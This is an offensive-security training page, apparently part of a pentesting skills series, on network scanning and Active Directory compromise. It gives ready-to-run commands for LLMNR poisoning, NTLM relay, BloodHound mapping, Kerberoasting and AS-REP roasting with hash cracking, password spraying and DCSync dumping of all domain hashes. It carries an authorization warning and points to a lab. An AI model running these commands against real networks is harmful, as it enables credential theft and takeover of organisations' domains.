![h](https://capsule-render.vercel.app/api?type=soft&color=0:2193b0,100:6dd5ed&height=90&section=header&text=Network%20%26%20Active%20Directory&fontSize=30&fontColor=ffffff)

[🦅 ← Codex Home](../README.md) · **Skill 03 of 10**

> 🦅 *"Web bugs pay the bills. Active Directory compromise pays the mortgage."* — **MIHx01**

> ⚠️ Scan and attack only networks you own or are authorized to test. Build the lab (GOAD) and go wild *there*.

```mermaid
flowchart LR
    S[Scan] --> E[Enumerate Services]
    E --> P[Poison LLMNR]
    P --> R[Relay / Capture]
    R --> B[BloodHound Map]
    B --> K[Kerberoast]
    K --> L[Lateral Move]
    L --> DA[Domain Admin]
```

---

## 🔱 Sub-skill 1 — Scanning & Enumeration

**📖 What it is:** finding open ports, then identifying the exact service and version behind each — your target list.

**🛠️ The Ways:**
```bash
nmap -p- --min-rate 1000 10.10.10.10            # fast, all ports
nmap -sCV -p 22,80,445 10.10.10.10              # deep: scripts + versions
nmap --script "smb-enum-shares,smb-vuln-*" -p445 10.10.10.10
```
Two-stage pattern: fast all-ports sweep, then deep-scan only what's open.

**📚 Resources:** [Nmap docs](https://nmap.org/book/man.html) · [HackTricks Pentesting Network](https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-network) · [My PortBlitz](https://github.com/mizazhaider-ceh/PortBlitz) · [pentrix-portscan](https://github.com/mizazhaider-ceh/pentrix-portscan)

**💡 MIHx01's Tips:** The NSE scripts (`-sC` and beyond) are where beginners stop and pros begin. Read the output fully — it often *names* the vuln.
> 🦅 *"An open port is a door left unlocked. `nmap` is just you jiggling every handle politely."*

---

## 🔱 Sub-skill 2 — Capture & Relay

**📖 What it is:** the foothold that starts most internal engagements — poison name resolution, catch a hash, relay it to a shell.

**🛠️ The Ways:**
```bash
responder -I eth0 -wd                           # poison LLMNR/NBT-NS, catch hashes
impacket-ntlmrelayx -tf targets.txt -smb2support  # relay live — no cracking needed
```

**📚 Resources:** [Responder](https://github.com/lgandx/Responder) · [Impacket](https://github.com/fortra/impacket) · [NetExec](https://github.com/Pennyw0rth/NetExec)

**💡 MIHx01's Tips:** Relaying beats cracking — if SMB signing is off on a target, you get a shell without ever knowing the password. Check signing first.
> 🦅 *"Windows shouts 'who am I?' into the void. Responder answers 'me, obviously.'"*

---

## 🔱 Sub-skill 3 — AD Enumeration (BloodHound)

**📖 What it is:** AD compromise is a *graph* problem. BloodHound ingests the whole domain and draws your path to Domain Admin.

**🛠️ The Ways:**
```bash
bloodhound-python -u user -p 'Pass1' -d corp.local -c all -ns 10.10.10.10
# then load into the BloodHound GUI → run "Shortest Path to Domain Admins"
```

**📚 Resources:** [BloodHound](https://github.com/SpecterOps/BloodHound) · [GOAD lab](https://orange-cyberdefense.github.io/GOAD/) · [The Hacker Recipes](https://www.thehacker.recipes/)

**💡 MIHx01's Tips:** BloodHound turns "I'm lost in this domain" into "here's my exact route in 4 hops." It's the single highest-leverage AD tool. (My web project **Vantage** is literally "BloodHound, but for web apps.")
> 🦅 *"Don't wander the castle. Ask BloodHound for the map, then walk straight to the throne."*

---

## 🔱 Sub-skill 4 — Credential Attacks (Kerberoast / AS-REP)

**📖 What it is:** extracting crackable credential material from AD's own Kerberos protocol.

**🛠️ The Ways:**
```bash
impacket-GetUserSPNs corp.local/user:Pass1 -request       # Kerberoast
impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass  # AS-REP roast
hashcat -m 13100 tgs.hash rockyou.txt    # crack Kerberoast
hashcat -m 18200 asrep.hash rockyou.txt  # crack AS-REP
```

**📚 Resources:** [ired.team Kerberos](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse) · [HackTricks AD](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)

**💡 MIHx01's Tips:** Service accounts have old, weak, *never-expiring* passwords — Kerberoast them first. One cracked `svc_sql` often owns half the domain.
> 🦅 *"Kerberos hands out tickets to anyone who asks. Crack the ticket, skip the line."*

---

## 🔱 Sub-skill 5 — Lateral Movement & DCSync

**📖 What it is:** spreading from one box to many, then stealing every hash in the domain.

**🛠️ The Ways:**
```bash
netexec smb 10.10.10.0/24 -u user -p 'Pass1'    # spray & find admin ("Pwn3d!")
impacket-secretsdump -just-dc corp.local/admin:Pass1@10.10.10.10  # DCSync = all hashes
```

**📚 Resources:** [NetExec](https://github.com/Pennyw0rth/NetExec) · [HackTricks Lateral Movement](https://book.hacktricks.xyz/windows-hardening/lateral-movement)

**💡 MIHx01's Tips:** `(Pwn3d!)` in NetExec output means local admin — chase those. DCSync is the endgame: you *become* the domain controller's memory.
> 🦅 *"Lateral movement is just visiting every room until one has the master key taped under the desk."*

---

[🦅 ← Codex Home](../README.md) · [Next: System Exploitation →](04-systems.md)

> 🦅 *"One foothold, one graph, one path to the top. That's the AD dance."* — **MIHx01**
